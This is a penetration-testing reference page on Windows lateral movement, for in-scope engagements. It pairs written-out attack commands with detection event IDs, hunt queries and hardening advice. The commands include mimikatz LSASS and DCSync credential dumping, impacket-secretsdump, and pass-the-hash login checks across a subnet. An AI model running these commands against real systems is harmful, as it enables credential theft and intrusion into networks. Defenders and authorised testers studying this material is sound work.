# Lateral Movement

Move from one host or account to another only when it is in scope and necessary to demonstrate impact. Every Windows lateral movement technique abuses a legitimate remote management or software distribution channel.

```text
Compromised WS01 (foothold)
├── [SMB / PsExec] ---> WS02 (workstation lateral)
├── [WMI / WinRM]  ---> SRV01 (server lateral)
└── [RDP / DCOM]   ---> DC01 (Domain Controller)
```

---

## Credential Material Types & Acquisition

| Material | What It Is | Lateral Movement Support |
|---|---|---|
| Plaintext password | Cleartext credential | Direct auth on all protocols |
| NTLM hash | `MD4(UTF16LE(password))` | Pass-the-Hash (SMB, WMI, WinRM, MSSQL, DCOM, RDP Restricted Admin) |
| Kerberos TGT / TGS | Ticket Granting Ticket / Service Ticket | Pass-the-Ticket (`KRB5CCNAME`, `Rubeus ptt`) |
| AES256 / AES128 key | Kerberos long-term key | Overpass-the-Hash (`impacket-getTGT -aesKey`) |

```cmd
:: From LSASS (requires local admin / SYSTEM)
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit

:: DCSync (requires DA or DCSync rights)
mimikatz.exe "lsadump::dcsync /domain:<DOMAIN> /all /csv" exit
```

```bash
# DCSync from Linux (see windows-privesc/credential-dumping.md for full methods)
impacket-secretsdump '<DOMAIN>/<USERNAME>:<PASSWORD>@<DC_IP>'
```

---

## Pre-Flight Checks

```bash
# 1. Verify credentials & local admin access ([+] Pwn3d!)
nxc smb <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>'
nxc smb <SUBNET>/24 -u '<USERNAME>' -H '<NT_HASH>'

# 2. Check open management ports & Defender status
nmap -p 22,135,139,445,3389,5985,5986 <TARGET_IP>
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'powershell Get-MpComputerStatus'
```

---

## Operational Comparison

| Technique | Port | Requires | Leaves Service | File on Disk | Auth Support | Noise / Notes |
|---|---|---|---|---|---|---|
| **PsExec** | `445` | Admin share (`ADMIN$`) | Yes (`PSEXESVC`) | Yes | Pass, PtH, Kerb | Noisy; quick shell |
| **SMBExec** | `445` | Admin share | Temp service | No | Pass, PtH, Kerb | Medium |
| **ATExec** | `445` | Admin share | Scheduled task | No | Pass, PtH, Kerb | Medium; single command |
| **WMIExec** | `135` + dynamic | Local admin | No | No | Pass, PtH, Kerb | Stealthier; preferred |
| **WinRM / `evil-winrm`** | `5985` / `5986` | WinRM enabled | No | No | Pass, PtH, Kerb | Clean interactive shell |
| **DCOM (`MMC20`)** | `135` + dynamic | Local admin | No | No | Pass, PtH, Kerb | Very stealthy |
| **RDP** | `3389` | RDP enabled | No | No | Pass, PtH (RAM) | Noisy; GUI access |
| **SSH** | `22` | OpenSSH enabled | No | No | Pass, Key | Stealthy; native on Win10/2019+ |
| **WSUS / SCCM** | Internal | WSUS / SCCM admin | No | No | Admin / MITM | Mass deployment |

---

## Detection & Hardening

### Key Event IDs

| Event ID | Meaning | Protocol / Technique |
|---|---|---|
| `4624` / `4625` | Successful / Failed logon (`Type 3` network, `Type 10` RDP) | All |
| `4648` | Explicit credential logon (`runas`) | All |
| `4672` | Special privileges assigned | Admin logon |
| `4688` | Process created (`WmiPrvSE`, `wsmprovhost`, `mmc.exe`) | WMI, WinRM, DCOM, SMB |
| `5140` / `7045` | Network share accessed / New service installed | SMB (`PsExec`, `smbexec`) |
| `4698` | Scheduled task created | `atexec`, GPO |
| `4778` / `4779` | RDP session connect / disconnect | RDP |
| Sysmon `1` / `3` | Process creation / Network connection | All |

### Detection Queries (Key Hunts)

```powershell
# Hunt for PsExec (service PSEXESVC installed)
Get-WinEvent -LogName System | Where-Object { $_.Id -eq 7045 -and $_.Message -match 'PSEXESVC' }

# Hunt for WMI lateral movement (WmiPrvSE spawning children)
Get-WinEvent -LogName Security | Where-Object { $_.Id -eq 4688 -and $_.Message -match 'WmiPrvSE' }

# Hunt for Pass-the-Hash (Logon Type 3 with NTLM)
Get-WinEvent -LogName Security | Where-Object { $_.Id -eq 4624 -and $_.Message -match 'NTLM' }

# Hunt for RDP lateral movement
Get-WinEvent -LogName 'Microsoft-Windows-TerminalServices-LocalSessionManager/Operational' |
    Where-Object { $_.Id -in @(21, 25) }
```

### Mitigations & Network Controls

| Attack | Mitigation |
|---|---|
| **PsExec / SMB exec** | Disable admin shares (`AutoShareWks=0`); block `TCP 445` between workstations via GPO Firewall |
| **Pass-the-Hash** | Enable **Protected Users** group, **Credential Guard** (VBS), and **LAPS**; disable NTLM where possible |
| **WMI** | Restrict WMI namespace permissions; firewall port `135` |
| **WinRM** | Disable WinRM on workstations; restrict via GPO to jump hosts |
| **DCOM** | Restrict DCOM permissions via Component Services; firewall port `135` |
| **RDP** | Enforce Network Level Authentication (NLA); disable Restricted Admin Mode |
| **WSUS HTTP** | Force WSUS over HTTPS and require update signing |
| **RMM tools** | Rotate RMM credentials; monitor unexpected deployment activity |
| **SSH** | Enforce key-based auth only; disable password auth |

---

## Record & Cleanup

* Source host and account
* Destination host
* Authentication material used
* Network path
* Access obtained
* Cleanup required (remove uploaded payloads, temporary services, scheduled tasks, WMI subscriptions, or firewall/registry changes)
